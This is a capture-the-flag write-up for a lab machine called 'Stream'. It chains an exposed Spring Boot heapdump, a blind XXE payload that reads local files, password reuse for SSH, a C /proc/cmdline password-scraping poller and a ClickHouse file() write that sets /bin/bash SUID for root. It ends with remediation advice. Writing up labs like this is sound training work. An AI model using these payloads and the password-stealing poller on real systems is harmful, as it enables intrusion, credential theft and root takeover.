# HTB Stream - Writeup

**Target:** `10.129.247.123` (`stream`) · **Difficulty:** Medium · **OS:** Linux

**Chain:** Actuator heapdump -> ClickHouse credentials -> Blind XXE -> Kafka SASL leak -> SSH foothold -> `/proc` password race -> ClickHouse `file()` write -> root

## Summary

Stream chains a leaked Spring Boot Actuator heapdump into ClickHouse access, uses a blind XXE in an AIDX XML ingest service to read files via an asynchronous ClickHouse-backed pipeline, pivots through Kafka credential reuse to SSH foothold, and escalates to root by winning a `/proc/*/cmdline` race against a cron-triggered ClickHouse client to steal the `default` user's password, then abuses `file()` write access to hijack a root-executed script.

## 1. Reconnaissance

```bash
nmap -sC -sV -p- 10.129.247.123 -oN nmap-all.txt
```

| Port | Service |
| --- | --- |
| 22 | OpenSSH |
| 80 | nginx (redirects to `api.htb-airport.htb`) |
| 8081 | Uvicorn/FastAPI - AIDX XML ingest |

Vhost added to `/etc/hosts`:

```text
10.129.247.123 api.htb-airport.htb db.htb-airport.htb htb-airport.htb
```

## 2. Actuator Heapdump

```bash
curl -s http://api.htb-airport.htb/actuator | python3 -m json.tool
```

Only `/actuator/heapdump` was exposed. Downloaded and analyzed with JDumpSpider:

```bash
curl -s http://api.htb-airport.htb/actuator/heapdump -o ~/Downloads/heapdump

git clone https://github.com/whwlsfb/JDumpSpider.git
cd JDumpSpider
mvn install:install-file -Dfile=lib/netbeans-lib-profiler.jar -DgroupId=netbeans -DartifactId=netbeans-lib-profiler -Dversion=1.0 -Dpackaging=jar
sed -i 's|<source>5</source>|<source>8</source>|; s|<target>5</target>|<target>8</target>|' pom.xml
mvn clean package
java -jar target/JDumpSpider-1.1-SNAPSHOT-full.jar ~/Downloads/heapdump
```

Leaked HikariCP credential:

```text
username = svc_events
password = Yl4aCgh4y2PnU
```

## 3. ClickHouse Access

ClickHouse is proxied through nginx on port 80 (not exposed directly on 8123):

```bash
curl -s "http://db.htb-airport.htb/?user=svc_events&password=Yl4aCgh4y2PnU&query=SHOW+DATABASES"
```

Returns `partner_feed`, containing a Kafka-backed flight-leg ingest pipeline (`flightleg_raw`, `flightleg_json`, and their Kafka/materialized-view counterparts).

## 4. Blind XXE in the AIDX Parser

`POST /feeds/aidx` on port 8081 accepts XML without validating it - parsing happens downstream, where an external entity is resolved. The entity result lands in the `RemarkFreeText` field and is readable back out of `flightleg_json` in ClickHouse (no out-of-band listener needed).

Payload:

```xml
<?xml version="1.0"?>
<!DOCTYPE IATA_AIDX_FlightLegNotifRQ [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<IATA_AIDX_FlightLegNotifRQ>
  <Originator>ZZ</Originator>
  <FlightLeg>
    <LegIdentifier>
      <Airline CodeContext="3">ZZ</Airline>
      <FlightNumber>999</FlightNumber>
      <DepartureAirport CodeContext="3">XXX</DepartureAirport>
      <ArrivalAirport CodeContext="3">YYY</ArrivalAirport>
      <OriginDate>2026-10-12</OriginDate>
      <RepeatNumber CurrentInd="true">1</RepeatNumber>
    </LegIdentifier>
    <LegData><RemarkFreeText>MARKER &xxe; ENDMARKER</RemarkFreeText></LegData>
  </FlightLeg>
</IATA_AIDX_FlightLegNotifRQ>
```

Send and read back:

```bash
curl -s -X POST http://10.129.247.123:8081/feeds/aidx \
  -H "Content-Type: application/xml" \
  --data-binary @payload.xml

curl -s "http://db.htb-airport.htb/?user=svc_events&password=Yl4aCgh4y2PnU&query=SELECT+JSONExtractString(event,'leg','all_fields','LegData','RemarkFreeText')+AS+r+FROM+partner_feed.flightleg_json+WHERE+ingested+%3E+now()+-+INTERVAL+2+MINUTE+AND+r+LIKE+'MARKER%25'+ORDER+BY+ingested+DESC+LIMIT+1+FORMAT+Vertical"
```

Confirmed `/etc/passwd` disclosure (users: `svc-infra`, `martin_cole`, `clickhouse`). Swapping the `SYSTEM` file path chained to:

- `/etc/systemd/system/kafka.service` -> revealed the Kafka config path
- `/opt/kafka_2.13-4.3.1/config/server.properties` -> leaked plaintext SASL credential:

```text
user_svc_infra="Ny2hdpme$bwT3"
```

## 5. Foothold - SSH as svc-infra

Kafka SASL password reused as the Linux account password:

```bash
sshpass -p 'Ny2hdpme$bwT3' ssh \
  -o PreferredAuthentications=password \
  -o PubkeyAuthentication=no \
  svc-infra@10.129.247.123
```

```text
uid=1000(svc-infra) gid=1000(svc-infra) groups=1000(svc-infra),100(users)
```

No sudo rights; standard SUID/capability set only.

## 6. Privilege Escalation - Finding the Vector

```bash
systemctl list-timers --all
```

`aidx-dlq-drainer.timer` fires every 2 minutes, running `/opt/ops/dlq_drainer.py` as root. Reading the script revealed:

- It reads a ClickHouse `default` password from `/etc/partner-sync/ch.pw` (not directly readable by `svc-infra`) and passes it as a `clickhouse-client --password` argument on every DLQ message it processes.
- It shells out to a formatter script, `/var/lib/clickhouse/user_files/aidx_quarantine.py`, as root.

Checked `/proc` mount options:

```bash
cat /proc/mounts | grep proc
```

No `hidepid` restriction - any user's `cmdline` (including root's) is world-readable.

## 7. Catching the Root Password via a `/proc` Race

`clickhouse-client` exposes its `--password` argument in `/proc/*/cmdline` briefly before zeroing it, so a Bash polling loop is too slow. Used a tight C poller instead:

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <dirent.h>
#include <fcntl.h>
#include <unistd.h>
#include <time.h>

int main(void) {
    char buf[8192];
    char path[64];
    FILE *log = fopen("/tmp/race.log", "a");
    if (!log) return 1;

    while (1) {
        DIR *d = opendir("/proc");
        if (!d) continue;
        struct dirent *e;
        while ((e = readdir(d))) {
            if (e->d_name[0] < '0' || e->d_name[0] > '9') continue;
            snprintf(path, sizeof(path), "/proc/%s/cmdline", e->d_name);
            int fd = open(path, O_RDONLY);
            if (fd < 0) continue;
            ssize_t n = read(fd, buf, sizeof(buf) - 1);
            close(fd);
            if (n <= 0) continue;
            buf[n] = 0;
            if (memmem(buf, n, "clickhouse-client", 17) &&
                memmem(buf, n, "--password", 10)) {
                fprintf(log, "=== %ld pid=%s ===\n", (long)time(NULL), e->d_name);
                fwrite(buf, 1, n, log);
                fputc('\n', log);
                fflush(log);
            }
        }
        closedir(d);
    }
}
```

```bash
gcc -O2 -o /tmp/race /tmp/race.c
nohup /tmp/race &
```

Forced the drainer to process a message immediately by producing to the DLQ topic directly (allowed due to `allow.everyone.if.no.acl.found=true` on the broker):

```bash
echo "trigger" | /opt/kafka_2.13-4.3.1/bin/kafka-console-producer.sh \
  --bootstrap-server localhost:9092 \
  --topic aidx.flightleg.dlq.v1

sleep 130
grep clickhouse-client /tmp/race.log
```

Captured:

```text
clickhouse-client --user default --password N3v3rs33nD4T4 -q "INSERT INTO aidx_ops.failed_ingest ..."
```

## 8. Root via ClickHouse `file()` Write

Confirmed the credential, then overwrote the root-executed formatter using ClickHouse's `file()` table function (the `default` user has `FILE` write privilege):

```bash
clickhouse-client --user default --password 'N3v3rs33nD4T4' -q "
INSERT INTO FUNCTION file('/var/lib/clickhouse/user_files/aidx_quarantine.py', 'LineAsString')
SELECT 'import os; os.system(\"chmod 4755 /bin/bash\")'
"
```

Triggered the drainer again, waited for the timer, and confirmed:

```bash
echo "trigger" | /opt/kafka_2.13-4.3.1/bin/kafka-console-producer.sh \
  --bootstrap-server localhost:9092 \
  --topic aidx.flightleg.dlq.v1

sleep 130
ls -la /bin/bash
# -rwsr-xr-x 1 root root 1446024 /bin/bash
```

Root:

```bash
/bin/bash -p
id
# euid=0(root)
cat /root/root.txt
cat /home/martin_cole/user.txt
```

## Credentials Obtained

| Stage | Credential | Source |
| --- | --- | --- |
| ClickHouse | `svc_events` / `Yl4aCgh4y2PnU` | Actuator heapdump |
| SSH foothold | `svc_infra` / `Ny2hdpme$bwT3` | XXE -> Kafka `server.properties` |
| ClickHouse root path | `default` / `N3v3rs33nD4T4` | `/proc` race on root's cron job |

## Vulnerability Summary

| # | Issue | Impact |
| --- | --- | --- |
| 1 | Exposed Spring Boot Actuator `/heapdump` | Leaked DB credentials from JVM memory |
| 2 | Blind XXE in AIDX XML parser | Arbitrary file read as `svc-infra` |
| 3 | Kafka SASL password reused as SSH password | Credential-reuse foothold |
| 4 | Root cron passes ClickHouse password via argv | Readable via `/proc/*/cmdline` (no `hidepid`) |
| 5 | ClickHouse `default` user has `FILE` privilege | Root script overwrite -> privilege escalation |
| 6 | `allow.everyone.if.no.acl.found=true` on Kafka | Unauthenticated topic production |

## Remediation

- Restrict Actuator endpoints in production; never leave `heapdump` unauthenticated.
- Disable external entity resolution in the XML parser (`resolve_entities=False`, `no_network=True`, `load_dtd=False`).
- Never reuse service credentials (Kafka SASL) as OS account passwords.
- Pass secrets to subprocesses via environment variables or stdin, never argv - `/proc/*/cmdline` is readable without `hidepid` restrictions.
- Remove `FILE` privilege from ClickHouse accounts that don't need it; isolate root-executed scripts from paths writable by lower-privileged services.
- Set Kafka ACLs explicitly instead of `allow.everyone.if.no.acl.found=true`.
